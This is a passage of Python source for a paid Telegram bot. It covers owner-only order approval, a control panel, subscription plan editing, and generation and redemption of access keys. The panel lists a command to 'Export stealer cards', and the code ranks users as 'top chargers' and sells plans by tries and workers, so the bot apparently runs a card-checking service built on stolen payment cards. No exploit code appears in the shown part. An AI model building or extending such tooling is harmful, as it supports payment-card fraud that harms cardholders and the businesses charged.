        f'<b>𝗨𝘀𝗲𝗿</b> -» {html.escape(name)} [{uname_display}]\n'
        f'<b>𝗜𝗗</b> -» <code>{uid}</code>\n'
        f'<b>𝗣𝗹𝗮𝗻</b> -» ${plan_price} → {plan_tries} tries\n'
        f'<b>𝗧𝗫 𝗜𝗗</b> -» <code>{html.escape(tx_id)}</code>'
    )
    owner_buttons = {
        "inline_keyboard": [[
            {
                "text": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲",
                "callback_data": f"shopord:a:{oid}",
                "style": "success",
                "icon_custom_emoji_id": "5260726538302660868",
            },
            {
                "text": "𝗥𝗲𝗷𝗲𝗰𝘁",
                "callback_data": f"shopord:r:{oid}",
                "style": "danger",
                "icon_custom_emoji_id": "5260342697075416641",
            },
        ]]
    }
    try:
        await bot.send_message(
            OWNER_ID, owner_text, parse_mode="HTML", reply_markup=owner_buttons,
        )
    except Exception:
        logger.exception("Failed to notify owner about order #%s", oid)


async def order_approve_callback(call: types.CallbackQuery):
    if call.from_user.id != OWNER_ID:
        await call.answer("⛔ 𝗡𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱", show_alert=True)
        return
    parts = call.data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    oid = int(parts[2])
    order = get_order(oid)
    if not order:
        await call.answer("⛔ 𝗢𝗿𝗱𝗲𝗿 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", show_alert=True)
        return
    if order["status"] != "pending":
        await call.answer(f"𝗢𝗿𝗱𝗲𝗿 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 {order['status']}", show_alert=True)
        return

    update_order_status(oid, "approved")
    await call.answer("𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅")

    try:
        await call.message.edit_text(
            call.message.text + f"\n\n{E_OK} <b>𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱</b>",
            parse_mode="HTML",
        )
    except Exception:
        pass

    try:
        await bot.send_message(
            order["user_id"],
            f'<b>𝗢𝗿𝗱𝗲𝗿 𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱</b> {E_OK}\n'
            f'{SEP}\n\n'
            f'{E_BOLT} <b>𝗢𝗿𝗱𝗲𝗿</b> -» <code>#{oid}</code>\n'
            f'𝗖𝗼𝗻𝘁𝗮𝗰𝘁 𝗼𝘄𝗻𝗲𝗿 𝗳𝗼𝗿 𝘆𝗼𝘂𝗿 𝗿𝗲𝗱𝗲𝗲𝗺 𝗸𝗲𝘆',
            parse_mode="HTML",
        )
    except Exception:
        logger.warning("Could not notify user %s about approved order #%s", order["user_id"], oid)


async def order_reject_callback(call: types.CallbackQuery):
    if call.from_user.id != OWNER_ID:
        await call.answer("⛔ 𝗡𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱", show_alert=True)
        return
    parts = call.data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    oid = int(parts[2])
    order = get_order(oid)
    if not order:
        await call.answer("⛔ 𝗢𝗿𝗱𝗲𝗿 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", show_alert=True)
        return
    if order["status"] != "pending":
        await call.answer(f"𝗢𝗿𝗱𝗲𝗿 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 {order['status']}", show_alert=True)
        return

    update_order_status(oid, "rejected")
    await call.answer("𝗥𝗲𝗷𝗲𝗰𝘁𝗲𝗱 ❌")

    try:
        await call.message.edit_text(
            call.message.text + f"\n\n{E_FAIL} <b>𝗥𝗲𝗷𝗲𝗰𝘁𝗲𝗱</b>",
            parse_mode="HTML",
        )
    except Exception:
        pass

    try:
        await bot.send_message(
            order["user_id"],
            f'<b>𝗢𝗿𝗱𝗲𝗿 𝗥𝗲𝗷𝗲𝗰𝘁𝗲𝗱</b> {E_FAIL}\n'
            f'{SEP}\n\n'
            f'{E_BOLT} <b>𝗢𝗿𝗱𝗲𝗿</b> -» <code>#{oid}</code>\n'
            f'𝗬𝗼𝘂𝗿 𝗼𝗿𝗱𝗲𝗿 𝘄𝗮𝘀 𝗿𝗲𝗷𝗲𝗰𝘁𝗲𝗱. 𝗖𝗼𝗻𝘁𝗮𝗰𝘁 𝘀𝘂𝗽𝗽𝗼𝗿𝘁 𝗶𝗳 𝘆𝗼𝘂 𝘁𝗵𝗶𝗻𝗸 𝘁𝗵𝗶𝘀 𝗶𝘀 𝗮𝗻 𝗲𝗿𝗿𝗼𝗿.',
            parse_mode="HTML",
        )
    except Exception:
        logger.warning("Could not notify user %s about rejected order #%s", order["user_id"], oid)


async def callback_owner_panel(call: types.CallbackQuery):
    if call.from_user.id != OWNER_ID:
        await call.answer("⛔ 𝗡𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱", show_alert=True)
        return
    await call.answer("𝗢𝘄𝗻𝗲𝗿 𝗣𝗮𝗻𝗲𝗹 ✅", show_alert=False)
    settings = get_settings()
    bot_enabled = settings.get("bot_enabled", True)
    toggle_text = "𝗢𝗳𝗳" if bot_enabled else "𝗢𝗻"
    toggle_style = "danger" if bot_enabled else "success"
    text = (
        f'<b>𝗢𝘄𝗻𝗲𝗿 𝗣𝗮𝗻𝗲𝗹</b> {E_BOLT}\n'
        f'{SEP}\n\n'
        f'{E_STAR} <b>𝗞𝗲𝘆𝘀 &amp; 𝗣𝗹𝗮𝗻𝘀</b>\n'
        f'<code>/gkey</code> [n] [plan] {E_ARROW} 𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗸𝗲𝘆𝘀\n'
        f'<code>/addp</code> [uid] [plan] {E_ARROW} 𝗔𝗱𝗱 𝗽𝗹𝗮𝗻 𝘁𝗼 𝘂𝘀𝗲𝗿\n'
        f'<code>/rmp</code> [uid] {E_ARROW} 𝗥𝗲𝗺𝗼𝘃𝗲 𝗽𝗹𝗮𝗻\n'
        f'<code>/bal</code> [uid] {E_ARROW} 𝗖𝗵𝗲𝗰𝗸 𝘂𝘀𝗲𝗿 𝗽𝗹𝗮𝗻\n'
        f'<code>/set_lmt</code> [n] {E_ARROW} 𝗦𝗲𝘁 𝗺𝗮𝘀𝘀 𝗹𝗶𝗺𝗶𝘁\n\n'
        f'{E_BOLT} <b>𝗨𝘀𝗲𝗿𝘀</b>\n'
        f'<code>/usersp</code> {E_ARROW} 𝗟𝗶𝘀𝘁 𝗽𝗿𝗲𝗺𝗶𝘂𝗺 𝘂𝘀𝗲𝗿𝘀\n'
        f'<code>/stats</code> {E_ARROW} 𝗕𝗼𝘁 𝘀𝘁𝗮𝘁𝗶𝘀𝘁𝗶𝗰𝘀\n'
        f'<code>/broad</code> [msg] {E_ARROW} 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁\n\n'
        f'{E_LOADING} <b>𝗣𝗿𝗼𝘅𝘆</b>\n'
        f'<code>/sys_proxy</code> {E_ARROW} 𝗦𝘆𝘀𝘁𝗲𝗺 𝗽𝗿𝗼𝘅𝘆\n'
        f'<code>/spoiler</code> {E_ARROW} 𝗧𝗼𝗴𝗴𝗹𝗲 𝘀𝗽𝗼𝗶𝗹𝗲𝗿\n\n'
        f'{E_OK} <b>𝗘𝘅𝗽𝗼𝗿𝘁</b>\n'
        f'<code>/exp</code> [n|all] {E_ARROW} 𝗘𝘅𝗽𝗼𝗿𝘁 𝘀𝘁𝗲𝗮𝗹𝗲𝗿 𝗰𝗮𝗿𝗱𝘀'
    )
    owner_kb = {"inline_keyboard": [
        [
            {
                "text": toggle_text,
                "callback_data": "botctl:toggle",
                "icon_custom_emoji_id": "5260726538302660868" if bot_enabled else "5260342697075416641",
                "style": toggle_style,
            },
            {
                "text": "𝗥𝗲𝘀𝘁𝗮𝗿𝘁",
                "callback_data": "botctl:restart",
                "icon_custom_emoji_id": "5303040337059543238",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗘𝗱𝗶𝘁 𝗣𝗹𝗮𝗻𝘀",
                "callback_data": f"{PE}main",
                "icon_custom_emoji_id": "5373346752671804066",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "icon_custom_emoji_id": "5445408306669582934",
                "style": "success",
            }
        ],
    ]}
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=owner_kb,
        disable_web_page_preview=True,
    )


async def callback_botctl_toggle(call: types.CallbackQuery):
    if call.from_user.id != OWNER_ID:
        await call.answer("⛔", show_alert=True)
        return
    settings = get_settings()
    current = settings.get("bot_enabled", True)
    set_setting("bot_enabled", not current)
    new_state = not current
    await call.answer(f"𝗕𝗼𝘁 {'𝗢𝗡' if new_state else '𝗢𝗙𝗙'}")
    toggle_text = "𝗢𝗳𝗳" if new_state else "𝗢𝗻"
    toggle_style = "danger" if new_state else "success"
    owner_kb = {"inline_keyboard": [
        [
            {
                "text": toggle_text,
                "callback_data": "botctl:toggle",
                "icon_custom_emoji_id": "5260726538302660868" if new_state else "5260342697075416641",
                "style": toggle_style,
            },
            {
                "text": "𝗥𝗲𝘀𝘁𝗮𝗿𝘁",
                "callback_data": "botctl:restart",
                "icon_custom_emoji_id": "5303040337059543238",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗘𝗱𝗶𝘁 𝗣𝗹𝗮𝗻𝘀",
                "callback_data": f"{PE}main",
                "icon_custom_emoji_id": "5373346752671804066",
                "style": "primary",
            },
        ],
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "icon_custom_emoji_id": "5445408306669582934",
                "style": "success",
            }
        ],
    ]}
    await call.message.edit_reply_markup(reply_markup=owner_kb)


async def callback_botctl_restart(call: types.CallbackQuery):
    if call.from_user.id != OWNER_ID:
        await call.answer("⛔", show_alert=True)
        return
    await call.answer("𝗥𝗲𝘀𝘁𝗮𝗿𝘁𝗶𝗻𝗴…")
    await call.message.edit_text(
        f"<b>𝗥𝗲𝘀𝘁𝗮𝗿𝘁𝗲𝗱!</b> {E_OK}",
        parse_mode="HTML",
    )
    await asyncio.sleep(0.6)
    os.execl(sys.executable, sys.executable, *sys.argv)


# ── Plan Editing (Owner) ──────────────────────────────────────────────────────

_PLAN_FIELDS = ["name", "days", "credits", "price", "workers"]
_PLAN_FIELD_LABELS = {"name": "𝗡𝗮𝗺𝗲", "days": "𝗗𝗮𝘆𝘀", "credits": "𝗖𝗿𝗲𝗱𝗶𝘁𝘀", "price": "𝗣𝗿𝗶𝗰𝗲", "workers": "𝗪𝗼𝗿𝗸𝗲𝗿𝘀"}


def _plans_list_text() -> str:
    plans = get_all_plans()
    lines = []
    for pk, p in plans.items():
        lines.append(
            f"<b>{pk}</b> ➜ {html.escape(p['name'])} | "
            f"{p['days']}d | {p['credits']}cr | {html.escape(str(p['price']))} | {p['workers']}w"
        )
    plan_display = "\n".join(lines) if lines else "<i>𝗡𝗼 𝗽𝗹𝗮𝗻𝘀</i>"
    return (
        f'{E_STAR} <b>𝗣𝗹𝗮𝗻𝘀</b>\n{SEP}\n\n'
        f'{plan_display}\n\n'
        f'{E_BOLT} <i>𝗧𝗮𝗽 𝗮 𝗽𝗹𝗮𝗻 𝘁𝗼 𝗲𝗱𝗶𝘁 / 𝗿𝗲𝗺𝗼𝘃𝗲</i>'
    )


def _plans_list_markup() -> dict:
    plans = get_all_plans()
    rows = []
    for pk, p in plans.items():
        rows.append([{
            "text": f"{pk}: {p['name']} — {p['price']}",
            "callback_data": f"{PE}e:{pk}",
            "icon_custom_emoji_id": "5296587908906511469",
            "style": "primary",
        }])
    rows.append([{
        "text": "𝗡𝗲𝘄 𝗣𝗹𝗮𝗻",
        "callback_data": f"{PE}add",
        "icon_custom_emoji_id": "5258165702707125574",
        "style": "success",
    }])
    rows.append([{
        "text": "« 𝗢𝘄𝗻𝗲𝗿 𝗣𝗮𝗻𝗲𝗹",
        "callback_data": "owner_panel",
        "icon_custom_emoji_id": "5445408306669582934",
        "style": "success",
    }])
    return {"inline_keyboard": rows}


def _plan_edit_markup(pk: str) -> dict:
    rows = []
    row = []
    for f in _PLAN_FIELDS:
        row.append({
            "text": f"𝗘𝗱𝗶𝘁 {_PLAN_FIELD_LABELS[f]}",
            "callback_data": f"{PE}f:{pk}:{f}",
            "icon_custom_emoji_id": "5296587908906511469",
            "style": "primary",
        })
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([
        {"text": "𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗹𝗮𝗻", "callback_data": f"{PE}d:{pk}",
         "icon_custom_emoji_id": "5260342697075416641", "style": "danger"},
    ])
    rows.append([
        {"text": "« 𝗣𝗹𝗮𝗻 𝗟𝗶𝘀𝘁", "callback_data": f"{PE}main",
         "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
    ])
    return {"inline_keyboard": rows}


def _plan_detail_text(pk: str) -> str | None:
    p = get_plan(pk)
    if not p:
        return None
    return (
        f'{E_STAR} <b>𝗣𝗹𝗮𝗻</b> <code>{html.escape(pk)}</code>\n{SEP}\n\n'
        f'<b>𝗡𝗮𝗺𝗲</b> -» <code>{html.escape(p["name"])}</code>\n'
        f'<b>𝗗𝗮𝘆𝘀</b> -» <code>{p["days"]}</code>\n'
        f'<b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> -» <code>{p["credits"]}</code> / 𝗱𝗮𝘆\n'
        f'<b>𝗣𝗿𝗶𝗰𝗲</b> -» <code>{html.escape(str(p["price"]))}</code>\n'
        f'<b>𝗪𝗼𝗿𝗸𝗲𝗿𝘀</b> -» <code>{p["workers"]}</code>'
    )


async def callback_planedit(call: types.CallbackQuery, state: FSMContext):
    if call.from_user.id != OWNER_ID:
        await call.answer("⛔ 𝗡𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱", show_alert=True)
        return

    data = call.data or ""
    rest = data[len(PE):]
    parts = rest.split(":", 2)
    sub = parts[0] if parts else ""

    # ── Plans list ────────────────────────────────────────────────────────
    if sub == "main":
        await state.finish()
        await call.message.edit_text(
            _plans_list_text(), parse_mode="HTML", reply_markup=_plans_list_markup())
        await call.answer()
        return

    # ── View / edit single plan ───────────────────────────────────────────
    if sub == "e" and len(parts) >= 2:
        pk = parts[1]
        text = _plan_detail_text(pk)
        if not text:
            await call.answer("𝗣𝗹𝗮𝗻 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", show_alert=True)
            return
        await state.finish()
        await call.message.edit_text(
            text, parse_mode="HTML", reply_markup=_plan_edit_markup(pk))
        await call.answer()
        return

    # ── Edit a plan field ─────────────────────────────────────────────────
    if sub == "f" and len(parts) >= 3:
        pk = parts[1]
        field = parts[2]
        if field not in _PLAN_FIELDS:
            await call.answer()
            return
        p = get_plan(pk)
        if not p:
            await call.answer("𝗣𝗹𝗮𝗻 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", show_alert=True)
            return
        label = _PLAN_FIELD_LABELS[field]
        current = p.get(field, "—")
        prompt = f'𝗦𝗲𝗻𝗱 𝘁𝗵𝗲 𝗻𝗲𝘄 <b>{label}</b> 𝘃𝗮𝗹𝘂𝗲.\n𝗖𝘂𝗿𝗿𝗲𝗻𝘁 -» <code>{html.escape(str(current))}</code>'
        await state.set_state(PlanEditStates.waiting_field_value)
        await state.update_data(pe_target="plan_field", pe_pk=pk, pe_field=field)
        await call.message.edit_text(
            f'{E_BOLT} <b>𝗘𝗱𝗶𝘁 𝗣𝗹𝗮𝗻</b> <code>{html.escape(pk)}</code>\n{SEP}\n\n{prompt}',
            parse_mode="HTML",
            reply_markup={"inline_keyboard": [[
                {"text": "« 𝗕𝗮𝗰𝗸", "callback_data": f"{PE}e:{pk}",
                 "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
            ]]},
        )
        await call.answer()
        return

    # ── Add new plan ──────────────────────────────────────────────────────
    if sub == "add":
        await state.set_state(PlanEditStates.waiting_add_line)
        await call.message.edit_text(
            f'{E_STAR} <b>𝗡𝗲𝘄 𝗣𝗹𝗮𝗻</b>\n{SEP}\n\n'
            f'{E_BOLT} 𝗦𝗲𝗻𝗱 𝗽𝗹𝗮𝗻 𝗱𝗲𝘁𝗮𝗶𝗹𝘀 𝘀𝗲𝗽𝗮𝗿𝗮𝘁𝗲𝗱 𝗯𝘆 <code>|</code>:\n'
            f'<code>key|name|days|workers|credits|price</code>\n\n'
            f'<i>𝗘𝘅: <code>4|Trial|1|1|100|$2</code></i>',
            parse_mode="HTML",
            reply_markup={"inline_keyboard": [[
                {"text": "« 𝗖𝗮𝗻𝗰𝗲𝗹", "callback_data": f"{PE}main",
                 "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
            ]]},
        )
        await call.answer()
        return

    # ── Delete plan — confirmation ────────────────────────────────────────
    if sub == "d" and len(parts) >= 2:
        pk = parts[1]
        p = get_plan(pk)
        if not p:
            await call.answer("𝗣𝗹𝗮𝗻 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", show_alert=True)
            return
        await state.finish()
        await call.message.edit_text(
            f'{E_FAIL} <b>𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗹𝗮𝗻?</b>\n{SEP}\n\n'
            f'<b>{html.escape(pk)}</b> — {html.escape(p["name"])} | {p["days"]}d | {p["credits"]}cr',
            parse_mode="HTML",
            reply_markup={"inline_keyboard": [[
                {"text": "𝗬𝗲𝘀, 𝗿𝗲𝗺𝗼𝘃𝗲", "callback_data": f"{PE}y:{pk}",
                 "icon_custom_emoji_id": "5260342697075416641", "style": "danger"},
                {"text": "« 𝗡𝗼", "callback_data": f"{PE}e:{pk}",
                 "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
            ]]},
        )
        await call.answer()
        return

    # ── Delete plan — confirmed ───────────────────────────────────────────
    if sub == "y" and len(parts) >= 2:
        pk = parts[1]
        p = get_plan(pk)
        if not p:
            await call.answer("𝗣𝗹𝗮𝗻 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", show_alert=True)
            return
        await asyncio.to_thread(delete_plan, pk)
        await call.answer("𝗥𝗲𝗺𝗼𝘃𝗲𝗱 ✅")
        await call.message.edit_text(
            _plans_list_text(), parse_mode="HTML", reply_markup=_plans_list_markup())
        return

    await call.answer()


async def planedit_field_handler(message: types.Message, state: FSMContext):
    if message.from_user.id != OWNER_ID:
        await state.finish()
        return
    text = (message.text or "").strip()
    if text.lower() == "/cancel":
        await state.finish()
        await message.reply(f"{E_BOLT} 𝗖𝗮𝗻𝗰𝗲𝗹𝗹𝗲𝗱.", parse_mode="HTML")
        return

    fsm = await state.get_data()
    target = fsm.get("pe_target", "")

    if target == "plan_field":
        pk = fsm.get("pe_pk", "")
        field = fsm.get("pe_field", "")
        p = get_plan(pk)
        if not p or field not in _PLAN_FIELDS:
            await state.finish()
            return
        if field in ("days", "credits", "workers"):
            if not text.isdigit():
                await message.reply(f"{E_FAIL} 𝗦𝗲𝗻𝗱 𝗮 𝘄𝗵𝗼𝗹𝗲 𝗻𝘂𝗺𝗯𝗲𝗿.", parse_mode="HTML")
                return
            val = int(text)
        else:
            val = text
        p[field] = val
        await asyncio.to_thread(save_plan, pk, p)
        await state.finish()
        label = _PLAN_FIELD_LABELS[field]
        await message.reply(
            f'{E_OK} <b>𝗣𝗹𝗮𝗻 {html.escape(pk)} 𝗨𝗽𝗱𝗮𝘁𝗲𝗱</b>\n{SEP}\n\n'
            f'<b>{label}</b> -» <code>{html.escape(str(val))}</code>',
            parse_mode="HTML",
        )
        return

    await state.finish()


async def planedit_add_handler(message: types.Message, state: FSMContext):
    if message.from_user.id != OWNER_ID:
        await state.finish()
        return
    text = (message.text or "").strip()
    if text.lower() == "/cancel":
        await state.finish()
        await message.reply(f"{E_BOLT} 𝗖𝗮𝗻𝗰𝗲𝗹𝗹𝗲𝗱.", parse_mode="HTML")
        return
    parts = [p.strip() for p in text.split("|")]
    if len(parts) != 6:
        await message.reply(
            f'{E_FAIL} 𝗙𝗼𝗿𝗺𝗮𝘁: <code>key|name|days|workers|credits|price</code>\n'
            f'<i>𝗘𝘅: <code>4|Trial|1|1|100|$2</code></i>',
            parse_mode="HTML",
        )
        return
    pk, name, days_s, workers_s, credits_s, price = parts
    if not pk or not name:
        await message.reply(f"{E_FAIL} 𝗞𝗲𝘆 𝗮𝗻𝗱 𝗻𝗮𝗺𝗲 𝗰𝗮𝗻𝗻𝗼𝘁 𝗯𝗲 𝗲𝗺𝗽𝘁𝘆.", parse_mode="HTML")
        return
    if not days_s.isdigit() or not workers_s.isdigit() or not credits_s.isdigit():
        await message.reply(f"{E_FAIL} 𝗗𝗮𝘆𝘀, 𝘄𝗼𝗿𝗸𝗲𝗿𝘀, 𝗮𝗻𝗱 𝗰𝗿𝗲𝗱𝗶𝘁𝘀 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗻𝘂𝗺𝗯𝗲𝗿𝘀.", parse_mode="HTML")
        return
    plan = {"name": name, "days": int(days_s), "workers": int(workers_s), "credits": int(credits_s), "price": price}
    await asyncio.to_thread(save_plan, pk, plan)
    await state.finish()
    await message.reply(
        f'{E_OK} <b>𝗣𝗹𝗮𝗻 𝗔𝗱𝗱𝗲𝗱</b>\n{SEP}\n\n'
        f'<b>𝗞𝗲𝘆</b> -» <code>{html.escape(pk)}</code>\n'
        f'<b>𝗡𝗮𝗺𝗲</b> -» <code>{html.escape(name)}</code>\n'
        f'<b>𝗗𝗮𝘆𝘀</b> -» <code>{days_s}</code>\n'
        f'<b>𝗪𝗼𝗿𝗸𝗲𝗿𝘀</b> -» <code>{workers_s}</code>\n'
        f'<b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> -» <code>{credits_s}</code>\n'
        f'<b>𝗣𝗿𝗶𝗰𝗲</b> -» <code>{html.escape(price)}</code>',
        parse_mode="HTML",
    )


# ── Owner Commands ────────────────────────────────────────────────────────────

_MAX_GKEYS = 50


async def gkey_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    args = message.text.split() if message.text else []
    if len(args) < 3:
        plans = await asyncio.to_thread(get_all_plans)
        plan_lines = "\n".join(
            f"<code>{pk}</code> ➜ {html.escape(p['name'])}"
            for pk, p in plans.items()
        )
        await message.reply(
            f"<b>𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗞𝗲𝘆𝘀</b> {E_BOLT}\n{SEP}\n\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/gkey [count] [plan]</code>\n\n"
            f"{E_STAR} <b>𝗣𝗹𝗮𝗻𝘀</b>\n{plan_lines}\n\n"
            f"𝗞𝗲𝘆 𝗳𝗼𝗿𝗺𝗮𝘁 ➜ <code>{html.escape(KEY_PREFIX)}…</code>",
            parse_mode="HTML",
        )
        return
    if not args[1].isdigit():
        await message.reply(
            f"<b>𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗞𝗲𝘆𝘀</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗖𝗼𝘂𝗻𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗮 𝗻𝘂𝗺𝗯𝗲𝗿",
            parse_mode="HTML",
        )
        return
    n = int(args[1])
    if n < 1 or n > _MAX_GKEYS:
        await message.reply(
            f"<b>𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗞𝗲𝘆𝘀</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗖𝗼𝘂𝗻𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 𝟭–{_MAX_GKEYS}",
            parse_mode="HTML",
        )
        return
    plan_key = args[2].strip()
    plans = await asyncio.to_thread(get_all_plans)
    if plan_key not in plans:
        plan_list = "\n".join(f"<code>{k}</code> ➜ {html.escape(p['name'])}" for k, p in plans.items())
        await message.reply(
            f"<b>𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗞𝗲𝘆𝘀</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗔𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲 𝗽𝗹𝗮𝗻𝘀:\n{plan_list}",
            parse_mode="HTML",
        )
        return
    plan = plans[plan_key]
    try:
        keys = await asyncio.to_thread(generate_keys, n, plan_key, plan["name"])
    except Exception:
        await message.reply(
            f"<b>𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗞𝗲𝘆𝘀</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗙𝗮𝗶𝗹𝗲𝗱 𝘁𝗼 𝗴𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗸𝗲𝘆𝘀",
            parse_mode="HTML",
        )
        return
    pname = html.escape(plan["name"])
    pdays = plan["days"]
    dur = f"1 day" if pdays == 1 else f"{pdays} days"
    key_lines = "\n".join(f"  · <code>{html.escape(k)}</code>" for k in keys)
    await message.reply(
        f"{E_OK} <b>𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲𝗱</b> — {n}x {pname} · {dur}\n\n"
        f"{E_STAR} <b>𝗣𝗹𝗮𝗻</b> · {pname}\n"
        f"{E_BOLT} <b>𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻</b> · {dur}\n"
        f"{E_LOADING} <b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> · {plan['credits']}\n\n"
        f'<tg-emoji emoji-id="5460980668378931880">🔒</tg-emoji> <b>𝗖𝗼𝗱𝗲𝘀</b>\n'
        f"{key_lines}\n\n"
        f"<code>/redeem CODE</code>",
        parse_mode="HTML",
    )


async def redeem_handler(message: types.Message):
    args = message.text.split(maxsplit=1) if message.text else []
    if len(args) < 2 or not args[1].strip():
        await message.reply(
            f"<b>𝗥𝗲𝗱𝗲𝗲𝗺</b> {E_BOLT}\n{SEP}\n\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/redeem {html.escape(KEY_PREFIX)}xxxxxxxx</code>",
            parse_mode="HTML",
        )
        return
    uid = message.from_user.id
    pdata = await asyncio.to_thread(get_premium, uid)
    if pdata and pdata.get("expiry", 0) > time.time():
        await message.reply(
            f"<b>𝗥𝗲𝗱𝗲𝗲𝗺</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗬𝗼𝘂 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗵𝗮𝘃𝗲 𝗮𝗻 𝗮𝗰𝘁𝗶𝘃𝗲 𝗽𝗹𝗮𝗻",
            parse_mode="HTML",
        )
        return
    key_text = args[1].strip()
    ok, code, extra = await asyncio.to_thread(redeem_key, uid, key_text)
    if ok and extra:
        plan = extra["plan"]
        expiry = extra["expiry"]
        expiry_str = expiry.strftime("%Y-%m-%d %H:%M UTC")
        dur = f"1 day" if plan['days'] == 1 else f"{plan['days']} days"
        await message.reply(
            f"{E_OK} <b>𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗔𝗰𝘁𝗶𝘃𝗮𝘁𝗲𝗱</b> — {html.escape(plan['name'])}\n{SEP}\n\n"
            f"{E_STAR} <b>𝗣𝗹𝗮𝗻</b> {E_ARROW} {html.escape(plan['name'])}\n"
            f"{E_BOLT} <b>𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻</b> {E_ARROW} {dur}\n"
            f"{E_BOLT} <b>𝗪𝗼𝗿𝗸𝗲𝗿𝘀</b> {E_ARROW} {plan['workers']}\n"
            f"{E_LOADING} <b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> {E_ARROW} {plan['credits']}/day\n"
            f"{E_BOLT} <b>𝗘𝘅𝗽𝗶𝗿𝘆</b> {E_ARROW} {expiry_str}\n\n"
            f"{E_OK} 𝗔𝗰𝘁𝗶𝘃𝗲",
            parse_mode="HTML",
        )
        return
    error_msgs = {
        "invalid_format": f"𝗞𝗲𝘆 𝗺𝘂𝘀𝘁 𝘀𝘁𝗮𝗿𝘁 𝘄𝗶𝘁𝗵 <code>{html.escape(KEY_PREFIX)}</code>",
        "not_found": "𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗼𝗿 𝘂𝗻𝗸𝗻𝗼𝘄𝗻 𝗸𝗲𝘆",
        "used": "𝗧𝗵𝗶𝘀 𝗸𝗲𝘆 𝗵𝗮𝘀 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗯𝗲𝗲𝗻 𝗿𝗲𝗱𝗲𝗲𝗺𝗲𝗱",
        "bad_plan": "𝗞𝗲𝘆 𝗽𝗹𝗮𝗻 𝗶𝘀 𝗰𝗼𝗿𝗿𝘂𝗽𝘁 — 𝗰𝗼𝗻𝘁𝗮𝗰𝘁 𝗮𝗱𝗺𝗶𝗻",
    }
    err_text = error_msgs.get(code, "𝗥𝗲𝗱𝗲𝗲𝗺 𝗳𝗮𝗶𝗹𝗲𝗱 — 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿")
    await message.reply(
        f"<b>𝗥𝗲𝗱𝗲𝗲𝗺</b> {E_FAIL}\n{SEP}\n\n{err_text}",
        parse_mode="HTML",
    )


_TOP_MEDALS = ["🥇", "🥈", "🥉", "4️⃣", "5️⃣"]

async def top_handler(message: types.Message):
    args = message.text.split() if message.text else []
    period_str = args[1].strip().lower() if len(args) > 1 else "1d"
    if period_str not in ("1d", "15d", "30d"):
        await message.reply(
            f"<b>𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱</b> {E_WARN}\n{SEP}\n\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/top 1d</code> | <code>15d</code> | <code>30d</code>",
            parse_mode="HTML",
        )
        return
    days = int(period_str.replace("d", ""))
    rows = await asyncio.to_thread(get_top_chargers, days)
    if not rows:
        await message.reply(
